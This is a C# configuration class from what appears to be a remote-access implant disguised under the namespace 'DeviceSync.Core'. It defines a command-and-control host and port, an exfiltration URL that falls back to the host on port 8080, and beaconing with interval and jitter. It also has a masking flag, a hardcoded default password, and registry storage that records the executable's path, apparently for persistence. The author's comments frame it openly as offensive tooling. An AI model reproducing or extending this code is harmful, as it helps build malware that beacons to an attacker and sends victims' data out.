namespace DeviceSync.Core;
  // read the code dont skid :3
  // oh and btw codes this on my red magic 11 pro on Acode 
  public sealed class Config
  {
      public string Host { get; set; } = "";
      public int Port { get; set; } = 443;
      public string Password { get; set; } = "P@ssw0rd123!";
      public string Psk { get; set; } = "";
      public string ExfilUrl { get; set; } = "";
      public bool Mask { get; set; } = true;
      public bool BeaconMode { get; set; }
      public int BeaconSeconds { get; set; } = 60;
      public int BeaconJitter { get; set; } = 37;
  
      public byte[] Key => string.IsNullOrEmpty(Psk) ? Array.Empty<byte>() : Convert.FromHexString(Psk);
      public string EffectiveExfil => !string.IsNullOrWhiteSpace(ExfilUrl) ? ExfilUrl : $"http://{Host}:8080/";
  
      public static Config Load()
      {
          var c = new Config();
          using var k = RegistryStore.Load();
          if (k == null) return c;
          c.Host = k.GetValue("host") as string ?? "";
          c.Port = k.GetValue("port") is int p ? p : 443;
          c.Password = k.GetValue("pw") as string ?? c.Password;
          c.Psk = k.GetValue("psk") as string ?? "";
          c.ExfilUrl = k.GetValue("exfil") as string ?? "";
          c.Mask = k.GetValue("mask") is int m && m == 1;
          return c;
      }
  
      public void Save()
      {
          using var k = RegistryStore.Create();
          k.SetValue("host", Host);
          k.SetValue("port", Port);
          k.SetValue("pw", Password);
          k.SetValue("psk", Psk);
          k.SetValue("exfil", ExfilUrl);
          k.SetValue("mask", Mask ? 1 : 0);
          k.SetValue("path", Paths.Exe);
      }
}